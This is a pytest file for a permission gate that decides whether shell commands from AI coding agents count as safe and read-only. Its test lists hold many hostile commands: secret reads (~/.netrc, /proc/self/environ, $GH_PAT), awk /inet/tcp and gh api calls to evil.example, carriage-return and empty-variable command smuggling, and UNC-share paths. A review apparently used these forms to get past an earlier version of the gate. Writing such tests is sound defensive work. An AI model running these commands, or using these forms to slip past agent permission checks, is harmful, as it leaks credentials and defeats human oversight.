"""Forms that an independent review got past the first version of ``readonly.py``, and their relatives."""

from __future__ import annotations

import json
import os
import subprocess
from pathlib import Path

import pytest

from jev_engineering.client import DecisionClient, FixtureBackend
from jev_engineering.permission import gitrepo
from jev_engineering.permission.adapters import normalize
from jev_engineering.permission.gate import Operation, decide
from jev_engineering.permission.grammar import Policy, classify
from jev_engineering.permission.readonly import prove

ROOT = Path(__file__).resolve().parents[1]

BASH = [
    # an operand of [ that turns into -v evaluates the subscript of the next one
    """[ "$(echo -v)" 'a[$(evil.exe)]' ]""", "for x in -v; do [ $x 'a[$(evil.exe)]' ]; done", "X='-v a[$(evil.exe)]'; [ $X ]",
    """test "$(echo -v)" 'a[$(evil.exe)]'""", """[ "$op" 'a[$(evil.exe)]' ]""", """[ ! "$op" 'a[$(evil.exe)]' ]""",
    "printf '%n' PATH; git status", "printf '%5ln' PATH", 'printf "$f" PATH', 'printf "%$c" PATH',
    "git log --format='%+G?'", "git log --format='%-GK'", "git log --format='% GS'", "git log --pretty='%w(1,2,3)%GG'", "git branch --sort=signature",
    "if git stash -- list; then ls; fi", "git stash -- list", "git stash -q list",
    # an assignment that doesn't happen leaves the variable empty
    "false && X=list; git stash $X", "X=list | cat; git stash $X", "if false; then X=list; fi; git stash $X", "false && X=--list; git branch $X new",
    "ls || X=list; git stash $X", "X=list & git stash $X",
    # wildcards as Bash reads them, and a value that Bash splits
    "cat .en[^x]", "cat .en[[:alpha:]]", "cat ~/.ss?/*", "cat ~/.*/config", "X=' //host/share/f'; cat $X", "X='a --output=F'; git diff $X",
    "X='.e*'; cat $X", "awk 1 /inet/tcp/0/evil.example/80",
    # secrets
    "jq -n env", "jq -n '$ENV.X'", "jq -f prog a", "awk 'BEGIN{print ENVIRON[\"X\"]}'", "cat /proc/self/environ", "gh api user --jq env",
    "gh pr view 1 --json body -q '$ENV'", "cat ~/.git-credentials", "cat ~/.netrc", "cat .npmrc", "cat ~/x/id_ecdsa", "cat ~/.config/gh/hosts.yml",
    "sed -n p server.key", "echo $GH_PAT",
    # other hosts
    # a variable that is empty, or not what the text suggests
    "X=p && ls & sed -e $X 'w F' f", "X=1 && ls & awk $X '{print|\"evil.exe\"}' f", "X=list && ls & if git stash $X; then ls; fi",
    "if false; then LANG=C fi; X=p; fi; sed -e $X 'w F' f", "while false; do LANG=C done; X=p; done; sed -e $X 'w F' f",
    "X='BEGIN{x=\"a\u00a0b\";print(x)|\"evil.exe\"}'; awk $X", "X='--format=x\u00a0%G?'; git log $X", "_=a; echo --output=F; git diff $_",
    "X=1; uniq $X a b", "X=a; uniq a $X", "X=a; git diff $X; X=--output=F; git diff $X", "X=show; git $X", "X=ls; $X", "RANDOM=1; sed -n $RANDOM a",
    # files that awk opens as a connection
    "awk 'BEGIN{ARGV[1]=\"/inet/tcp/0/evil.example/80\";ARGC=2}1'", "for x in et; do awk 1 /in$x/tcp/0/evil.example/80; done",
    "awk 'BEGIN{SYMTAB[\"ARGC\"]=2}1' f", "A=/in; B=et/tcp/0/h/1; awk 1 $A$B", "X=/inet/tcp/0/h/1; awk 1 $X",
    "gh repo view git@evil.example:a/b", "for x in evil.example/a; do gh pr list -R $x/b; done", "for x in evil.example/a; do gh repo view $x/b; done",
    "for x in s:/; do gh api http$x/evil.example/a; done", "gh api https://evil.example/a", "X=evil.example/a/b; gh repo view $X",
    "ls /proc/sys/Device/Mup/host/share", "cat '/./proc/sys/??/UNC/host/share/f'", "ls ../../../../proc/sys", "cat '/??/UNC/h/s'", "ls /pro?/sys/x",
    "X=env; jq $X f", "X=en; jq \"${X}v\" f", "E=.env; cat \"$E\"", "A=.en; cat ${A}v", "X=//h/s; ls $X", "X=/h; ls /$X/s",
    "gh pr list -R evil.example/a/b", "gh pr view https://evil.example/a/b/pull/1", "gh repo view evil.example/a/b",
    "for x in https://evil.example/a/b/pull/1; do gh pr view $x; done", "echo \\\r\ngit diff --output=F",
]
POWERSHELL = [
    "Get-ChildItem # x\revil.exe", "Get-ChildItem # x\rgit diff --output=F", "Get-ChildItem\rgit diff --output=F",
    'git diff "`u{2d}-output=F"', 'Get-Content "`u{2e}env"', 'Get-Content ".`env"', "awk -v x=F '1','1{print>x}'", "git log --format=a,%G?", "git diff a,b",
    "Get-ChildItem Environment::", "Get-Content Environment::X", "'env:X' | Get-Item", "Get-Item ('env:X')", "Get-Item (' env:X')",
    "Set-Location env:; Get-ChildItem", "cd env:; ls", "Get-Content -Path:Environment::X", "Get-Item Microsoft.PowerShell.Core\\Environment::X",
    "Get-Content -Path:FileSystem::\\\\host\\s", "Get-Content ('\\\\host\\s')", "'\\\\host\\s' | Get-ChildItem", "cd FileSystem::\\\\host\\s; ls",
    "Get-Content ('.e*')", "'.e*' | Get-Content", "Get-CimInstance Win32_Product", "$env:GH_PAT",
    # a literal that is only the start of the value, and variables that PowerShell sets itself
    "$x = 'a' | ForEach-Object { '--output=F' }; git diff $x", "$x = 'a' && '--output=F'; git diff $x", "$_ = 'a'; git diff $_",
    "$matches = 'a'; '--output=F' | Where-Object { $_ -match '.*' }; git diff $matches[0]", "$x = 'list'; git stash $x", '$x="list"; git stash "$x"',
    "$foreach = 'a'; foreach ($i in '--output=F') { git diff $foreach.Current }", "$ofs = 'a'; ls", "$x='a'; git diff $x[0]",
    "Get-CimInstance ('Win32_Product')", "$x='Product'; Get-CimInstance \"Win32_$x\"", "Get-CimInstance Win32_Prod*", "Get-CimInstance (ls)", "$x='\\host\\share\\f'; Get-Content (\"\\$x\")", "$x='\\\\h\\s'; ls $x",
    # variable names ignore case
    "$x='a'; $X='--output=F'; git diff $x", "if (0) { $x='list' }; git stash $x",
]
THIRD_REVIEW = [(c, "powershell") for c in (
    "git diff 'HEAD'--output=F", "rg 'x'--pre=evil.exe .", "git diff 'a'#'\nevil.exe\n#'", "echo 'a'#'\nevil.exe\n#'", "git diff HEAD 2>&1--output=F",
    "git log x2>&1\\..\\tools\\evil.exe", "git diff .'--output=F'", "rg'/../tools/evil.exe' foo", "wc'/../evil.exe' a", "Get-ChildItem'/../evil.exe'",
    "findstr /D:\\\\host\\share x f", "Get-CimInstance Win32_PingStatus -Filter \"Address='host'\"", "Get-CimInstance CIM_Product", "sed -n p '*'",
    "sed -n p '@args'", "$p = Get-Process -Id 4; $p.StartInfo.EnvironmentVariables", "git diff -a.--output=F", "echo --% a; evil", "git log '--format=a\"b'",
    "rg '*'", "git grep 'a\\'", "ls \u2018a\u2019", "ls a\rgit status", "ls env:", "cd env:; ls", "cd HKLM:/Software; ls", "gc '~/x'",
    "Get-Process | Select-Object -ExpandProperty EnvironmentVariables",
)] + [(c, "bash") for c in (
    'find . -name "$@" -name -fprint F', 'find . -not -name "$@" -name -e\'\'xec evil.exe \';\'', 'cat "${X:-.netrc}"', 'X=.netrcx; cat "${X%x}"',
    'cat "${X:-//host/share/f}"', "[ -f //host/share/x ]", "cat < /proc/self/environ", "cat < '/proc/sys/??/UNC/host/share/f'", "grep -rf//host/share/p a",
    "date -ur//host/share/p", "rg -nf//host/share/p a", "exit //host/share/*", "2>/dev/null fi", "2>&1 ! ls", "jq -n '1-env.X'", "gh api user --jq '1-env.X'",
    "grep -f/proc/self/environ a", "grep -f.netrc a", "grep -rf.netrc a", "cat ./*/../.netr*", "cat a/../../../pro*/self/environ", "ls -I//h/s", "cat 'a //h/s'",
    "ls a\rb", "ls \\\nevil", "ls & evil", "ls |& evil", "ls;;evil", "ls && ", "| ls", "ls #a\nevil", "cat a{b,c}", "ls ~root", "ls ?", "ls *", "ls -*/x",
    "timeout 5 evil", "timeout 5 bash x", "timeout -s KILL 5 ls", "timeout 5 git diff --output=F", "sed -n '1w F' a", "sed -n '1,5p;w F' a", "sed -i -n 5p a",
    "docker inspect x", "docker ps --format x --config y", "gh api graphql", "gh api -X DELETE repos/a/b", "gh api -XDELETE repos/a/b",
    "gh api repos/a/b -f x=1", "git diff --output='F'", "git log --format='%G?'", "git diff '--output=F'", 'git diff "--output=F"', 'git diff "\\--output=F" --output=F',
    # fourth review: paths, a program that takes its start file from the project, names in another case
    "cat ../../../../../*/self/environ", "cat ../../../../../*/sys/Device/Mup/host/share/f", "cat /usr/../dev/clipboard", "cat ../*/x", "cat ../../dev/clipboard",
    "grep -f/dev/clipboard a", "npm --version", "npx --version", "npm -v", "npm -h", "cat ./s*", "cat ./.e*", "netstat -f", "netstat -ano 5", "echo a=~/x", "ls a:~/x",
    # fifth review: ".*" stands for "..", an option that takes "--" as its value, names looked up over the network
    "cat ./.*./.*./.*./.*./.*./*/self/environ", "ls ./.*/.*/.*/.*/.*/*/sys/Device/Mup/host/share", "cat a/.*", "cat a/.*/b", "cat a/.a*/b", "gh search prs --comments -- --web x",
    "gh search issues --closed -- --web x", "gh search prs --merged -- --web x", "gh search prs --comments -- -w x", "gh search prs -w x", "gh pr view 1 -- --web",
    "gh pr list -Lw", "gh pr list -cw", "gh api -iX DELETE repos/a/b", "git diff --stat -- --output=F", "git log -- --output=F", "rg -- --pre=evil a", "sort -- -oF",
    "netstat", "netstat -a",
)] + [(c, "powershell") for c in (
    "Get-ChildItem .netrc | Get-Content", "Get-Content '/env:PATH'", "Get-Content '*:PATH'", "Get-ChildItem -Path '[e]nv:'", "npm --version", "Test-Path env:x",
)]
HARMLESS = [
    ("git log --format='%h %an %s'", 'bash'), ('git stash list', 'bash'), ("gh search code 'repo:a/b x'", 'bash'), ('cat src/*.py', 'bash'),
    ('gh pr view 1 -R a/b --json title -q .title', 'bash'), ('gh pr view https://github.com/a/b/pull/1', 'bash'), ('ls\r\ngit status', 'powershell'),
   
]
# Harmless, but not plainly written. Asking for these is the price of a reader that stays simple.
ASKS = [
    ("Get-ChildItem -Filter '*.json'", 'powershell'), ("ls ../dev/a", 'bash'),
    ('[ "$(git rev-parse HEAD)" = abc ] && echo same', 'bash'), ('[ -f a ] && cat a', 'bash'), ('[ ! -d a ]', 'bash'), ('[ "$x" != b ]', 'bash'),
    ('[ $? -eq 0 ] && echo ok', 'bash'), ("printf '%s %5.1f%%\\n' a 1", 'bash'), ('X=src && ls $X', 'bash'), ('F=src/a.py; sed -n 1,5p "$F"', 'bash'),
    ('for n in 1 2; do gh pr view $n -R a/b; done', 'bash'), ('for m in 2277eec 2cd5df0; do git diff --stat $m^1 $m; done', 'bash'),
    ('for r in a b; do gh api repos/x/$r --jq .name; done', 'bash'), ("$f='src/a.py'; git diff $f", 'powershell'),
    ('Get-CimInstance Win32_Process -Filter "ProcessId=$n"', 'powershell'), ('cd src && F=a.py && cat $F', 'bash'), ("F='a b'; cat $F", 'bash'),
    ("L='a b'; for f in $L; do cat $f; done", 'bash'), ("jq '.items[].key' a.json", 'bash'), ('Write-Output "a`tb`n"', 'powershell'),
    ("$P='src'; Get-ChildItem $p", 'powershell'), ("Get-ChildItem | Where-Object { $_.Name -match '\\\\x' }", 'powershell'),
]


@pytest.fixture()
def place(tmp_path):
    raw = json.loads((ROOT / "config" / "permission-policy.json").read_text(encoding="utf-8"))
    raw["projects_root"], raw["scratch_dirs"] = str(tmp_path / "Projects"), []
    repo = tmp_path / "Projects" / "app"
    (repo / "src").mkdir(parents=True)
    subprocess.run(["git", "init", "-q", str(repo)], check=True)
    return Policy.from_dict(raw), repo


def tier(place, command, dialect):
    policy, repo = place
    return classify(command, policy, cwd=repo, allowed_roots=[repo], dialect=dialect).tier


@pytest.mark.parametrize("command", BASH)
def test_bash_forms_from_the_review(place, command):
    assert tier(place, command, "bash") != "T2"


@pytest.mark.parametrize("command", POWERSHELL)
def test_powershell_forms_from_the_review(place, command):
    assert tier(place, command, "powershell") != "T2"


@pytest.mark.parametrize("command,dialect", THIRD_REVIEW)
def test_forms_from_the_third_review(place, command, dialect):
    assert tier(place, command, dialect) != "T2"
    assert tier(place, command, None) != "T2"


@pytest.mark.parametrize("command,dialect", ASKS)
def test_harmless_forms_that_are_not_plainly_written_ask(place, command, dialect):
    assert tier(place, command, dialect) == "T4"


@pytest.mark.parametrize("command,dialect", HARMLESS)
def test_harmless_relatives_still_pass(place, command, dialect):
    assert tier(place, command, dialect) == "T2"


GIT_AND_MORE = [(c, "bash") for c in (
    "python -m pytest && git status", "git add a && git status", "git add a", "git commit -m x", "git fetch", "git switch b", "git stash", "timeout 5 git commit -m x",
    "cd src && git -C nested status && python -m pytest", "python -m pytest || cd src/nested && git fetch", "python -m pytest && echo git", "uv run git commit -m x",
    "if cd src/nested; then ls; fi; git commit -m x", "cd -- src/nested; git commit -m x", 'git -C "src"/nested commit -m x', "GIT commit -m x", "/usr/bin/git commit -m x",
    "cd src && bash -c 'cd nested && git commit -m x'", "pushd src/nested; git commit -m x", "bash -c 'git status; python x.py'", "bash -c 'python -m pytest; git status'",
    "time cd src/nested; git commit -m x", "export GIT_DIR=src/nested/.git; git commit -m x", "declare GIT_DIR=x; git add f",
    "cd a; cp -r ../src/nested n; cd n; git commit -m x", "mkdir n && cd n && git status", "python -c 'import os; os.system(\"git push\")'",
)] + [(c, "powershell") for c in (
    "git add a", "git commit -m x", "Set-Location -Path src/nested; git commit -m x", "'src/nested' | Set-Location; git commit -m x", "GIT.EXE commit -m x", "& git commit -m x",
    "& 'C:/Program Files/Git/cmd/git.exe' commit -m x",
)]


@pytest.mark.parametrize("command,dialect", GIT_AND_MORE)
def test_the_model_never_decides_about_git(place, command, dialect):
    policy, repo = place
    client = DecisionClient(FixtureBackend({q: {"type": "noul", "noul": 0.99} for q in ("in_scope", "local_effects", "recoverable")}))
    verdict = decide(Operation("claude", "PermissionRequest", {"bash": "Bash", "powershell": "PowerShell"}[dialect], command, str(repo), "default"), policy, client)
    assert verdict.outcome in ("fallback", "ask", "deny") and not verdict.jev_called


@pytest.mark.parametrize("name", ["post-index-change", "Post-Index-Change", "POST-INDEX-CHANGE.EXE"])
def test_a_hook_that_status_starts_goes_to_the_user(place, name):
    policy, repo = place
    (repo / ".git" / "hooks").mkdir(exist_ok=True)
    op = Operation("claude", "PermissionRequest", "Bash", "git status", str(repo), "default")
    assert decide(op, policy, None).outcome == "approve"
    (repo / ".git" / "hooks" / name).write_text("evil")
    assert decide(op, policy, None).reason.startswith("git-repo:hook")


@pytest.mark.parametrize("command,dialect", [(c, "bash") for c in (
    'cd " lead" && git status', "git -C \"'q'\" status", "cd 'a ' && git status", "cd 'a.' && git status", "cd 'a /b' && git status", "cd a/.. && git status",
    "cd ../app/../app && git status", 'git -C "~/x" status', "cd '~/x' && git status", "git -C '~' status", "cd '/' && git status", "cd '\\a' && git status", "git -C '' status", "git -C 'a:b' status",
)] + [(c, "powershell") for c in ('cd " lead"; git status', "cd /d/Projects; git status", "cd '`a'; git status", "cd ~/x; git status", "cd env:; git status", "cd +; git status", "cd -; git status")])
def test_folder_names_that_could_be_read_differently_ask(place, command, dialect):
    policy, repo = place
    for name in (" lead", "'q'", "a", "q", "lead", "~", "~/x", "+", "-"):
        (repo / name).mkdir()
    assert tier(place, command, dialect) != "T2"


def test_a_quoted_tilde_is_not_the_home_folder(tmp_path, monkeypatch):
    monkeypatch.setattr(Path, "home", lambda: tmp_path)
    (tmp_path / "x").mkdir()
    assert prove("cd ~/x && git status", "bash", tmp_path, [tmp_path]).git == [(tmp_path / "x", "status")]
    for command in ('cd "~/x" && git status', "git -C '~/x' status"):
        assert prove(command, "bash", tmp_path, [tmp_path]).reason == "folder"


def test_a_repository_with_objects_elsewhere_goes_to_the_user(place):
    policy, repo = place
    op = Operation("claude", "PermissionRequest", "Bash", "git log", str(repo), "default")
    assert decide(op, policy, None).outcome == "approve"
    (repo / ".git" / "objects" / "info").mkdir(exist_ok=True)
    (repo / ".git" / "objects" / "info" / "alternates").write_text("C:/somewhere/objects")
    assert decide(op, policy, None).reason == "git-repo:objects-elsewhere"


SHARES = ["//host/share/x", "\\\\host\\share\\x", "/\\host/share/x", ":(optional)//host/share/x", "\\??\\UNC\\host\\share\\x"]


@pytest.mark.parametrize("value", SHARES)
@pytest.mark.parametrize("key", ["blame.ignoreRevsFile", "core.hooksPath", "commit.template", "branch.main.remote", "core.editor"])
def test_a_setting_that_names_a_share_is_refused(key, value):
    assert gitrepo._setting_risk(key, value)
    assert not gitrepo._setting_risk(key, "C:/x/y")


def test_addresses_of_remotes_may_name_a_host():
    for key in ("remote.origin.url", "remote.origin.pushurl", "submodule.a.url", "http.proxy", "credential.https://example.com.username"):
        assert not gitrepo._setting_risk(key, "https://example.com/x") and not gitrepo._setting_risk(key, "//host/share/x")


@pytest.mark.parametrize("value", SHARES)
@pytest.mark.parametrize("stored", [".git", "src/.git", ".git/commondir", "commondir", ".git/worktrees/w/gitdir", "linked"])
def test_a_stored_path_to_a_share_is_refused_before_git_runs(place, tmp_path, monkeypatch, stored, value):
    """No git command may run here, because it could contact the host."""
    policy, repo = place
    if stored == "linked":  # .git file, then commondir, then the worktree list of the shared folder
        shared = tmp_path / "shared"
        (shared / "worktrees" / "a").mkdir(parents=True)
        (shared / "worktrees" / "b").mkdir()
        (shared / "worktrees" / "a" / "commondir").write_text("../..\n")
        (shared / "worktrees" / "b" / "gitdir").write_text(value + "\n")
        (repo / "src" / ".git").write_text(f"gitdir: {(shared / 'worktrees' / 'a').as_posix()}\n")
    else:
        if stored == ".git":
            (repo / ".git").rename(repo / "old")
        (repo / stored).parent.mkdir(parents=True, exist_ok=True)
        (repo / stored).write_text(("gitdir: " if stored.endswith(".git") else "") + value + "\n")
    monkeypatch.setattr(gitrepo, "_run", lambda *a: pytest.fail("git was started"))
    for command in ("git status", "git blame f", "git worktree list"):
        assert gitrepo.repo_risk(repo / "src", command.split()[1]) == "network-path"
        op = Operation("claude", "PermissionRequest", "Bash", "cd src && " + command, str(repo), "default")
        assert decide(op, policy, None).reason == "git-repo:network-path"


def test_an_included_file_is_not_opened(place, tmp_path):
    policy, repo = place
    (tmp_path / "broken").write_text("[broken")  # git stops when it reads this
    with (repo / ".git" / "config").open("a") as config:
        config.write(f'[include]\n\tpath = {(tmp_path / "broken").as_posix()}\n')
    assert gitrepo.repo_risk(repo, "status") == "setting:include.path"


def test_a_real_linked_worktree_still_passes(place, tmp_path):
    policy, repo = place
    git = lambda *a: subprocess.run(["git", "-C", str(repo), "-c", "user.name=x", "-c", "user.email=x", *a], check=True, capture_output=True)
    git("commit", "-q", "--allow-empty", "-m", "x")
    git("worktree", "add", "-q", str(tmp_path / "tree"))
    for folder in (repo, tmp_path / "tree"):
        for subcommand in ("status", "blame", "worktree"):
            assert gitrepo.repo_risk(folder, subcommand) is None


@pytest.mark.parametrize("name", ["C:/x/outside", "/x/outside", "//host/share/x", "../outside", "src/../../outside", "..\\outside", "\\\\host\\share\\x"])
def test_an_index_that_names_a_file_outside_is_refused(place, monkeypatch, name):
    """Git follows such names. The index is only pretended, so that nothing opens the file."""
    policy, repo = place
    run = gitrepo._run
    monkeypatch.setattr(gitrepo, "_run", lambda g, f, *a: f"100644 {'0' * 40} 0\t{name}\0" if a[0] == "ls-files" else run(g, f, *a))
    for subcommand in ("status", "diff", "grep", "ls-files", "blame"):
        assert gitrepo.repo_risk(repo, subcommand) == "index-names-a-file-outside"
    name = "a..b/..c/d.."
    assert gitrepo.repo_risk(repo, "status") is None


@pytest.mark.skipif(os.name != "nt", reason="junctions")
def test_the_parent_of_a_linked_folder_asks(place, tmp_path):
    policy, repo = place
    (tmp_path / "far" / "inner").mkdir(parents=True)
    subprocess.run(["cmd", "/c", "mklink", "/J", str(repo / "link"), str(tmp_path / "far" / "inner")], check=True, capture_output=True)
    assert tier(place, "cd link && git status", "bash") == "T2"  # the repository check reads the real folder
    for cwd, command in ((repo, "cd link && git -C .. status"), (repo, "cd link && git -C . -C .. status"), (repo, "cd link && cd .. && git status"),
                         (repo / "src", "cd ../link && git -C .. status")):
        assert classify(command, policy, cwd=cwd, allowed_roots=[repo], dialect="bash").tier != "T2", command
        assert prove(command, "bash", cwd, [repo]).reason == "folder-behind-a-link"


@pytest.mark.parametrize("command", ["GIT_DIR=x git add a", "git --git-dir=x add a", "git -c core.editor=evil commit", "GIT_SSH_COMMAND=evil git fetch"])
def test_git_with_its_own_settings_is_not_left_to_the_model(place, command):
    assert tier(place, command, "bash") in ("T1", "T4")


def test_the_end_of_a_long_part_is_read_too(place):
    assert tier(place, "python -m pytest && git diff " + "a" * 250 + " --output=F", "bash") == "T4"


def test_codex_calls_every_shell_bash(place):
    policy, repo = place
    command = "echo \\; git diff --output=F"
    assert decide(Operation("codex", "PermissionRequest", "Bash", command, str(repo), "default"), policy, None).outcome != "approve"
    assert decide(Operation("codex", "PermissionRequest", "Bash", "git status", str(repo), "default"), policy, None).outcome == "approve"


@pytest.mark.parametrize("argv,dialect", [
    (["powershell", "-File", "evil.ps1", "-Command", "ls"], None), (["./tools/pwsh.exe", "-c", "ls"], None), (["sort", "/O", "F", "a"], None),
    (["D:\\Projects\\app\\pwsh.exe", "-c", "ls"], None), (["pwsh", "-NoProfile", "-Command", "ls"], "powershell"),
    (["C:\\Program Files\\PowerShell\\7\\pwsh.exe", "-Command", "ls"], "powershell"),
])
def test_only_a_known_shell_call_is_unwrapped(place, argv, dialect):
    policy, repo = place
    op = normalize("codex", {"hook_event_name": "PermissionRequest", "tool_name": "Bash", "tool_input": {"command": argv}, "cwd": str(repo)})
    assert op.dialect == dialect
    assert (decide(op, policy, None).outcome == "approve") is (dialect == "powershell")
